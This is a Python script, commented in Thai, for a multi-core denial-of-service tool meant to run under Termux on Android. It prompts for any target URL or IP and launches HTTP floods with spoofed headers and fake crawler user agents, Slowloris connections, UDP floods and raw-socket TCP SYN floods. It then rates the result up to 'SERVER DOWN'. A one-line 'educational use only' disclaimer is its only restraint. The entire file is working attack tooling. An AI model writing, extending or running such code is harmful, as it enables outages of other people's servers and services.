import asyncio
import aiohttp
import random
import time
import threading
import sys
import json
import os
import multiprocessing
import socket
from concurrent.futures import ProcessPoolExecutor, ThreadPoolExecutor
from datetime import datetime
import psutil  # สำหรับ monitor CPU/RAM
import requests

class TermuxDDoSTester:
    def __init__(self):
        self.total_requests = 0
        self.total_bytes = 0
        self.active_connections = 0
        self.is_running = False
        self.start_time = None
        self.packet_count = 0
        self.total_gb = 0
        
        # Detect CPU cores for Termux
        self.cpu_cores = self.detect_cpu_cores()
        print(f"✅ Detected {self.cpu_cores} CPU cores")
        
        # Performance monitoring
        self.performance_stats = {
            'cpu_usage': [],
            'ram_usage': [],
            'network_usage': []
        }
        
        # Enhanced User-Agents สำหรับ Termux
        self.user_agents = [
            'Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 12; SM-S906N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36',
            'Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (iPad; CPU OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Googlebot/2.1 (+http://www.google.com/bot.html)',
            'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)'
        ]
        
        # Referrers สำหรับ mobile
        self.referrers = [
            'https://m.facebook.com/',
            'https://mobile.twitter.com/',
            'https://m.youtube.com/',
            'https://m.reddit.com/',
            'https://www.google.com/',
            'https://m.bing.com/',
            'https://duckduckgo.com/',
            'https://www.amazon.com/'
        ]
        
        # Payload optimization สำหรับ Termux
        self.payload_size = 5000  # ลดขนาดเพื่อประหยัด RAM
        self.max_workers_per_core = 50  # Workers ต่อ CPU core
        self.custom_payload = None

    def detect_cpu_cores(self):
        """ตรวจสอบจำนวน CPU cores"""
        try:
            # ลองใช้หลายวิธี
            cores = multiprocessing.cpu_count()
            
            # สำหรับ Termux บน Android
            if hasattr(os, 'sysconf'):
                if 'SC_NPROCESSORS_ONLN' in os.sysconf_names:
                    cores = os.sysconf('SC_NPROCESSORS_ONLN')
            
            # อ่านจาก /proc/cpuinfo ถ้าเป็น Linux
            if os.path.exists('/proc/cpuinfo'):
                with open('/proc/cpuinfo', 'r') as f:
                    cpuinfo = f.read()
                cores = cpuinfo.count('processor\t:')
            
            return max(1, cores)  # อย่างน้อย 1 core
        
        except:
            return 4  # default

    async def optimized_http_flood(self, session, url, worker_id, core_id, max_duration=3600):
        """HTTP Flood ที่ optimize สำหรับ Termux"""
        start_time = time.time()
        requests_per_worker = 0
        
        while self.is_running and (time.time() - start_time < max_duration):
            try:
                # เลือก attack type แบบสุ่ม
                attack_type = random.choice(['get_light', 'get_medium', 'post_light'])
                
                if attack_type in ['get_light', 'get_medium']:
                    # GET requests ที่เบาๆ
                    params_count = random.randint(2, 5) if attack_type == 'get_light' else random.randint(5, 10)
                    params = '&'.join([f'p{i}={random.randint(1,1000)}' for i in range(params_count)])
                    target_url = f"{url}?{params}&_={int(time.time()*1000)}"
                    
                    headers = {
                        'User-Agent': random.choice(self.user_agents),
                        'Accept': '*/*',
                        'Accept-Encoding': 'gzip, deflate',
                        'Accept-Language': 'en-US,en;q=0.9',
                        'Cache-Control': 'no-cache',
                        'Connection': 'keep-alive' if random.random() > 0.3 else 'close',
                        'Referer': random.choice(self.referrers),
                        'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
                    }
                    
                    async with session.get(target_url, headers=headers, timeout=5, ssl=False) as response:
                        content = await response.read()
                        with threading.Lock():
                            self.total_requests += 1
                            self.total_bytes += len(content)
                            self.packet_count += 1
                        requests_per_worker += 1
                
                elif attack_type == 'post_light':
                    # POST requests ที่เบา
                    headers = {
                        'User-Agent': random.choice(self.user_agents),
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Accept': '*/*',
                        'Referer': random.choice(self.referrers)
                    }
                    
                    data = '&'.join([f'field{i}={random.randint(1,1000)}' for i in range(random.randint(3, 7))])
                    
                    async with session.post(url, headers=headers, data=data, timeout=5, ssl=False) as response:
                        content = await response.read()
                        with threading.Lock():
                            self.total_requests += 1
                            self.total_bytes += len(content) + len(data)
                            self.packet_count += 1
                        requests_per_worker += 1
                
                # Adaptive sleep based on performance
                sleep_base = 0.01
                if requests_per_worker > 100:
                    sleep_base = 0.005
                elif requests_per_worker > 500:
                    sleep_base = 0.001
                
                await asyncio.sleep(random.uniform(sleep_base, sleep_base * 2))
                
            except Exception as e:
                # ลด sleep เมื่อมี error
                await asyncio.sleep(0.001)

    async def termux_slowloris(self, session, url, duration=300):
        """Slowloris ที่ optimize สำหรับ Termux"""
        try:
            headers = {
                'User-Agent': random.choice(self.user_agents),
                'Content-Length': str(random.randint(100000, 500000)),
                'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive'
            }
            
            # สร้าง partial request
            request_lines = [f"GET {url} HTTP/1.1\r\n"]
            for key, value in headers.items():
                request_lines.append(f"{key}: {value}\r\n")
            
            # ไม่ปิด headers
            request_lines.append("X-Incomplete: true\r\n")
            
            host = url.split('://')[1].split('/')[0]
            port = 443 if url.startswith('https') else 80
            
            reader, writer = await asyncio.open_connection(
                host, port,
                ssl=url.startswith('https')
            )
            
            # ส่ง request line
            writer.write(request_lines[0].encode())
            await writer.drain()
            
            with threading.Lock():
                self.active_connections += 1
            
            # ส่ง headers ทีละน้อย
            start_time = time.time()
            headers_sent = 1  # เริ่มจาก request line
            
            while time.time() - start_time < duration and self.is_running:
                if headers_sent < len(request_lines):
                    writer.write(request_lines[headers_sent].encode())
                    await writer.drain()
                    headers_sent += 1
                
                # รอแบบสุ่ม
                await asyncio.sleep(random.uniform(10, 30))
            
        except Exception:
            pass
        finally:
            with threading.Lock():
                self.active_connections -= 1

    def udp_flood_worker(self, target_ip, target_port, worker_id, duration=300):
        """UDP Flood Worker สำหรับ Termux"""
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration and self.is_running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                
                # สร้าง packet ขนาดเล็กเพื่อประหยัด CPU
                packet_size = random.randint(64, 1024)
                data = os.urandom(packet_size)
                
                # ส่งไปยัง port ต่างๆ
                port = target_port if target_port > 0 else random.randint(1, 65535)
                
                sock.sendto(data, (target_ip, port))
                packets_sent += 1
                
                with threading.Lock():
                    self.packet_count += 1
                    self.total_bytes += packet_size
                
                sock.close()
                
                # Sleep แบบสุ่ม
                time.sleep(random.uniform(0.001, 0.01))
                
            except Exception:
                time.sleep(0.001)
        
        return packets_sent

    def tcp_syn_flood_worker(self, target_ip, target_port, worker_id, duration=300):
        """TCP SYN Flood Worker สำหรับ Termux"""
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < duration and self.is_running:
            try:
                # สร้าง raw socket (ต้องมี root บน Termux)
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                except:
                    # Fallback ใช้ normal socket
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.1)
                    
                    try:
                        sock.connect((target_ip, target_port))
                        packets_sent += 1
                        with threading.Lock():
                            self.packet_count += 1
                    except:
                        pass
                    
                    sock.close()
                    time.sleep(0.001)
                    continue
                
                # สร้าง SYN packet
                src_port = random.randint(1024, 65535)
                src_ip = f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
                
                # TCP Header (simplified)
                tcp_header = bytearray(20)
                # Source port
                tcp_header[0:2] = src_port.to_bytes(2, 'big')
                # Destination port
                tcp_header[2:4] = target_port.to_bytes(2, 'big')
                # Sequence number
                tcp_header[4:8] = random.randint(0, 4294967295).to_bytes(4, 'big')
                # Flags (SYN)
                tcp_header[13] = 0x02
                
                sock.sendto(bytes(tcp_header), (target_ip, target_port))
                packets_sent += 1
                
                with threading.Lock():
                    self.packet_count += 1
                    self.total_bytes += len(tcp_header)
                
                sock.close()
                
                time.sleep(random.uniform(0.001, 0.01))
                
            except Exception:
                time.sleep(0.001)
        
        return packets_sent

    def start_performance_monitor(self):
        """เริ่ม monitoring performance บน Termux"""
        def monitor():
            while self.is_running:
                try:
                    # CPU usage
                    cpu_percent = psutil.cpu_percent(interval=1)
                    
                    # RAM usage
                    ram = psutil.virtual_memory()
                    ram_percent = ram.percent
                    
                    # Network (simplified)
                    net_io = psutil.net_io_counters()
                    bytes_sent = net_io.bytes_sent
                    
                    # เก็บสถิติ
                    self.performance_stats['cpu_usage'].append(cpu_percent)
                    self.performance_stats['ram_usage'].append(ram_percent)
                    self.performance_stats['network_usage'].append(bytes_sent)
                    
                    # เก็บแค่ 60 ค่า (1 นาที)
                    for key in self.performance_stats:
                        if len(self.performance_stats[key]) > 60:
                            self.performance_stats[key].pop(0)
                    
                except Exception:
                    pass
                
                time.sleep(1)
        
        threading.Thread(target=monitor, daemon=True).start()

    def show_termux_stats(self):
        """แสดงสถิติแบบ optimize สำหรับ Termux"""
        def display():
            last_time = time.time()
            last_requests = 0
            last_bytes = 0
            last_packets = 0
            
            while self.is_running:
                current_time = time.time()
                elapsed = current_time - last_time
                
                if elapsed >= 2.0:  # อัพเดททุก 2 วินาทีเพื่อลด CPU
                    with threading.Lock():
                        current_requests = self.total_requests
                        current_bytes = self.total_bytes
                        current_packets = self.packet_count
                    
                    rps = (current_requests - last_requests) / elapsed
                    bps = (current_bytes - last_bytes) / elapsed
                    pps = (current_packets - last_packets) / elapsed
                    
                    # คำนวณหน่วย
                    total_gb = current_bytes / (1024**3)
                    mbps = (bps * 8) / (1024**2)
                    
                    # รับ CPU/RAM usage
                    cpu_usage = self.performance_stats['cpu_usage'][-1] if self.performance_stats['cpu_usage'] else 0
                    ram_usage = self.performance_stats['ram_usage'][-1] if self.performance_stats['ram_usage'] else 0
                    
                    # Clear screen สำหรับ Termux
                    os.system('clear')
                    
                    print("\n" + "="*70)
                    print("📱 TERMUX DDoS TESTER - MULTI-CORE OPTIMIZED")
                    print("="*70)
                    print(f"🎯 CPU Cores: {self.cpu_cores} | ⚡ Usage: {cpu_usage:.1f}% | 💾 RAM: {ram_usage:.1f}%")
                    print("-"*70)
                    print(f"📊 RPS: {rps:.0f}/sec | 📦 PPS: {pps:.0f}/sec")
                    print(f"🚀 Speed: {mbps:.2f} Mbps | 💾 Data: {total_gb:.3f} GB")
                    print(f"📨 Requests: {current_requests:,} | 📦 Packets: {current_packets:,}")
                    print(f"🔗 Connections: {self.active_connections:,}")
                    print(f"⏱️  Time: {int(current_time - (self.start_time or current_time))}s")
                    
                    # Progress bar
                    if hasattr(self, 'attack_duration'):
                        progress = min(100, int((current_time - self.start_time) / self.attack_duration * 100))
                        bar_length = 30
                        filled = int(bar_length * progress / 100)
                        bar = '█' * filled + '░' * (bar_length - filled)
                        print(f"\n📊 Progress: [{bar}] {progress}%")
                    
                    print("="*70)
                    print("📱 Press Ctrl+C to stop")
                    print("="*70)
                    
                    last_requests = current_requests
                    last_bytes = current_bytes
                    last_packets = current_packets
                    last_time = current_time
                
                time.sleep(0.5)
        
        threading.Thread(target=display, daemon=True).start()

    async def start_multi_core_attack(self, url, total_workers, duration):
        """เริ่มการโจมตีแบบใช้หลาย CPU cores"""
        print(f"\n🚀 Starting attack with {self.cpu_cores} CPU cores...")
        
        # คำนวณ workers ต่อ core
        workers_per_core = min(self.max_workers_per_core, total_workers // self.cpu_cores)
        total_workers = workers_per_core * self.cpu_cores
        
        print(f"📊 Workers per core: {workers_per_core}")
        print(f"📊 Total workers: {total_workers}")
        
        # สร้าง connector ที่ optimize
        connector = aiohttp.TCPConnector(
            limit=workers_per_core * 10,
            ttl_dns_cache=60,
            force_close=True,
            enable_cleanup_closed=True,
            use_dns_cache=True,
            ssl=False  # ปิด SSL verify เพื่อประหยัด CPU
        )
        
        timeout = aiohttp.ClientTimeout(
            total=10,
            connect=5,
            sock_read=5,
            sock_connect=5
        )
        
        async with aiohttp.ClientSession(
            connector=connector,
            timeout=timeout
        ) as session:
            
            tasks = []
            
            # สร้าง tasks ตามจำนวน cores
            for core in range(self.cpu_cores):
                # HTTP Flood workers
                for i in range(workers_per_core):
                    worker_id = core * workers_per_core + i
                    task = asyncio.create_task(
                        self.optimized_http_flood(session, url, worker_id, core, duration)
                    )
                    tasks.append(task)
                
                # Slowloris workers (น้อยกว่า)
                if core < self.cpu_cores // 2:  # ใช้แค่ครึ่งหนึ่งของ cores
                    task = asyncio.create_task(
                        self.termux_slowloris(session, url, duration)
                    )
                    tasks.append(task)
            
            # รันทั้งหมดพร้อมกัน
            await asyncio.gather(*tasks, return_exceptions=True)

    def start_udp_flood_parallel(self, target_ip, target_port, duration):
        """เริ่ม UDP Flood แบบ parallel"""
        print(f"\n🎯 Starting UDP Flood on {target_ip}:{target_port}")
        
        # ใช้ ThreadPoolExecutor สำหรับ parallel execution
        with ThreadPoolExecutor(max_workers=self.cpu_cores) as executor:
            futures = []
            
            # สร้าง worker ตามจำนวน cores
            for i in range(self.cpu_cores):
                future = executor.submit(
                    self.udp_flood_worker,
                    target_ip, target_port, i, duration
                )
                futures.append(future)
            
            # รอจนครบเวลา
            for future in futures:
                try:
                    future.result(timeout=duration + 5)
                except:
                    pass

    def start_tcp_syn_flood_parallel(self, target_ip, target_port, duration):
        """เริ่ม TCP SYN Flood แบบ parallel"""
        print(f"\n🎯 Starting TCP SYN Flood on {target_ip}:{target_port}")
        
        with ThreadPoolExecutor(max_workers=self.cpu_cores) as executor:
            futures = []
            
            for i in range(self.cpu_cores):
                future = executor.submit(
                    self.tcp_syn_flood_worker,
                    target_ip, target_port, i, duration
                )
                futures.append(future)
            
            for future in futures:
                try:
                    future.result(timeout=duration + 5)
                except:
                    pass

    def run_multi_attack_termux(self, url, attack_type='combo', duration_minutes=10):
        """รันการโจมตีแบบต่างๆ บน Termux"""
        print("\n" + "="*70)
        print("📱 TERMUX MULTI-CORE DDoS TESTER")
        print("="*70)
        
        # แยกข้อมูลจาก URL
        if '://' in url:
            target_url = url
            target_host = url.split('://')[1].split('/')[0]
            try:
                target_ip = socket.gethostbyname(target_host)
            except:
                target_ip = target_host
        else:
            target_url = f"http://{url}"
            target_ip = url
            target_host = url
        
        target_port = 80
        
        print(f"🎯 Target URL: {target_url}")
        print(f"🎯 Target IP: {target_ip}")
        print(f"🎯 Target Host: {target_host}")
        print(f"⏱️  Duration: {duration_minutes} minutes")
        print(f"💻 CPU Cores: {self.cpu_cores}")
        print("="*70)
        
        self.is_running = True
        self.start_time = time.time()
        self.attack_duration = duration_minutes * 60
        
        # เริ่ม performance monitor
        self.start_performance_monitor()
        
        # แสดงสถิติ
        self.show_termux_stats()
        
        print("\n🚀 Starting attack in 3 seconds...")
        time.sleep(3)
        
        try:
            duration_seconds = duration_minutes * 60
            
            if attack_type == 'http':
                # HTTP Flood เท่านั้น
                asyncio.run(self.start_multi_core_attack(
                    target_url, 
                    self.cpu_cores * self.max_workers_per_core,
                    duration_seconds
                ))
                
            elif attack_type == 'udp':
                # UDP Flood เท่านั้น
                self.start_udp_flood_parallel(target_ip, target_port, duration_seconds)
                
            elif attack_type == 'tcp':
                # TCP SYN Flood เท่านั้น
                self.start_tcp_syn_flood_parallel(target_ip, target_port, duration_seconds)
                
            elif attack_type == 'combo':
                # Combo Attack - ใช้ ProcessPoolExecutor สำหรับ parallel
                with ProcessPoolExecutor(max_workers=min(3, self.cpu_cores)) as executor:
                    # HTTP Flood
                    http_future = executor.submit(
                        lambda: asyncio.run(self.start_multi_core_attack(
                            target_url,
                            self.cpu_cores * self.max_workers_per_core // 2,
                            duration_seconds
                        ))
                    )
                    
                    # UDP Flood
                    udp_future = executor.submit(
                        self.start_udp_flood_parallel,
                        target_ip, target_port, duration_seconds
                    )
                    
                    # รอทั้งสองเสร็จ
                    http_future.result(timeout=duration_seconds + 10)
                    udp_future.result(timeout=duration_seconds + 10)
                    
        except KeyboardInterrupt:
            print("\n\n🛑 Attack stopped by user")
        except Exception as e:
            print(f"\n⚠️  Error: {e}")
        finally:
            self.is_running = False
            time.sleep(2)
            
            # แสดงสรุป
            self.show_final_summary()

    def show_final_summary(self):
        """แสดงสรุปการโจมตี"""
        elapsed = time.time() - self.start_time
        total_gb = self.total_bytes / (1024**3)
        avg_rps = self.total_requests / elapsed if elapsed > 0 else 0
        avg_mbps = (self.total_bytes * 8) / (elapsed * 1024 * 1024) if elapsed > 0 else 0
        
        os.system('clear')
        
        print("\n" + "="*70)
        print("📊 ATTACK SUMMARY - TERMUX")
        print("="*70)
        print(f"⏱️  Duration: {elapsed:.1f}s ({elapsed/60:.1f}m)")
        print(f"📨 Requests: {self.total_requests:,}")
        print(f"📦 Packets: {self.packet_count:,}")
        print(f"💾 Data: {total_gb:.3f} GB")
        print(f"⚡ Avg RPS: {avg_rps:.1f}")
        print(f"🚀 Avg Speed: {avg_mbps:.2f} Mbps")
        print(f"💻 CPU Cores Used: {self.cpu_cores}")
        print("="*70)
        
        # Performance analysis
        if self.performance_stats['cpu_usage']:
            avg_cpu = sum(self.performance_stats['cpu_usage']) / len(self.performance_stats['cpu_usage'])
            avg_ram = sum(self.performance_stats['ram_usage']) / len(self.performance_stats['ram_usage'])
            print(f"📊 Avg CPU: {avg_cpu:.1f}% | Avg RAM: {avg_ram:.1f}%")
        
        # Damage assessment
        if avg_rps > 500:
            result = "💀 SERVER DOWN - High impact"
        elif avg_rps > 200:
            result = "🔥 HEAVY LOAD - Significant impact"
        elif avg_rps > 50:
            result = "⚠️  MEDIUM LOAD - Noticeable impact"
        elif avg_rps > 10:
            result = "🟡 LIGHT LOAD - Minor impact"
        else:
            result = "🟢 MINIMAL IMPACT - Server strong"
        
        print(f"\n🎯 RESULT: {result}")
        print("="*70)

def install_dependencies():
    """ติดตั้ง dependencies ที่จำเป็นสำหรับ Termux"""
    print("📦 Installing dependencies for Termux...")
    
    dependencies = [
        'aiohttp',
        'psutil',
        'requests'
    ]
    
    import subprocess
    import sys
    
    for dep in dependencies:
        try:
            __import__(dep.replace('-', '_'))
            print(f"✅ {dep} already installed")
        except ImportError:
            print(f"📦 Installing {dep}...")
            subprocess.check_call([sys.executable, "-m", "pip", "install", dep])
    
    print("\n✅ All dependencies installed!")

def check_termux_permissions():
    """ตรวจสอบ permissions บน Termux"""
    print("🔍 Checking Termux permissions...")
    
    # ตรวจสอบ storage permission
    try:
        test_file = "/data/data/com.termux/files/home/test.txt"
        with open(test_file, 'w') as f:
            f.write("test")
        os.remove(test_file)
        print("✅ Storage permission: OK")
    except:
        print("⚠️  Storage permission may be limited")
    
    # ตรวจสอบ internet
    try:
        import socket
        socket.create_connection(("8.8.8.8", 53), timeout=3)
        print("✅ Internet connection: OK")
    except:
        print("❌ No internet connection")
    
    # ตรวจสอบ CPU
    try:
        cores = multiprocessing.cpu_count()
        print(f"✅ CPU cores: {cores}")
    except:
        print("⚠️  Could not detect CPU cores")

def main():
    """ฟังก์ชันหลักสำหรับ Termux"""
    # Clear screen
    os.system('clear')
    
    print("="*70)
    print("📱 TERMUX DDoS TESTER - MULTI-CORE OPTIMIZED")
    print("="*70)
    print("\n⚠️  DISCLAIMER: For educational purposes only!")
    print("    Use only on servers you own!")
    print("="*70)
    
    # ตรวจสอบ dependencies
    check = input("\n🔧 Check and install dependencies? (y/n): ").lower()
    if check == 'y':
        install_dependencies()
        check_termux_permissions()
    
    # เลือก attack type
    print("\n" + "="*70)
    print("🔧 SELECT ATTACK TYPE:")
    print("="*70)
    print("1. HTTP Flood (Layer 7 - Recommended)")
    print("2. UDP Flood (Layer 4 - Fast)")
    print("3. TCP SYN Flood (Layer 4 - Effective)")
    print("4. Combo Attack (HTTP + UDP - Most Powerful)")
    print("="*70)
    
    attack_choice = input("\nSelect attack type (1-4, default 1): ").strip() or "1"
    
    attack_types = {
        '1': 'http',
        '2': 'udp', 
        '3': 'tcp',
        '4': 'combo'
    }
    
    attack_type = attack_types.get(attack_choice, 'http')
    
    # รับ target
    target = input("\n🎯 Enter target (URL or IP): ").strip()
    
    if not target:
        print("❌ Target required")
        return
    
    # Duration
    try:
        duration = int(input(f"⏱️  Duration in minutes (1-60, default 5): ") or "5")
        duration = max(1, min(duration, 60))
    except:
        duration = 5
    
    # Workers
    try:
        workers = int(input(f"👥 Workers per core (1-100, default 20): ") or "20")
        workers = max(1, min(workers, 100))
    except:
        workers = 20
    
    # Confirm
    print("\n" + "="*70)
    print("📋 ATTACK CONFIGURATION:")
    print(f"   Attack Type: {attack_type.upper()}")
    print(f"   Target: {target}")
    print(f"   Duration: {duration} minutes")
    print(f"   Workers per core: {workers}")
    print("="*70)
    
    confirm = input("\n🚀 Start attack? (y/n): ").lower()
    if confirm != 'y':
        print("❌ Attack cancelled")
        return
    
    # เริ่มการโจมตี
    tester = TermuxDDoSTester()
    tester.max_workers_per_core = workers
    
    print("\n" + "="*70)
    print("🚀 STARTING ATTACK...")
    print("="*70)
    print("📱 Running on Termux")
    print(f"💻 Using {tester.cpu_cores} CPU cores")
    print(f"👥 {workers} workers per core")
    print("="*70)
    
    try:
        tester.run_multi_attack_termux(target, attack_type, duration)
    except KeyboardInterrupt:
        print("\n\n🛑 Program stopped")
    except Exception as e:
        print(f"\n❌ Error: {e}")

if __name__ == "__main__":
    # Termux-specific setup
    try:
        # Set event loop policy for Termux
        if sys.platform == 'linux':
            asyncio.set_event_loop_policy(asyncio.DefaultEventLoopPolicy())
        
        # Increase file descriptors limit สำหรับ Termux
        try:
            import resource
            soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
            resource.setrlimit(resource.RLIMIT_NOFILE, (4096, hard))
        except:
            pass
        
        # Run main
        main()
        
    except KeyboardInterrupt:
        print("\n\n❌ Program terminated by user")
    except Exception as e:
        print(f"\n❌ Error: {e}")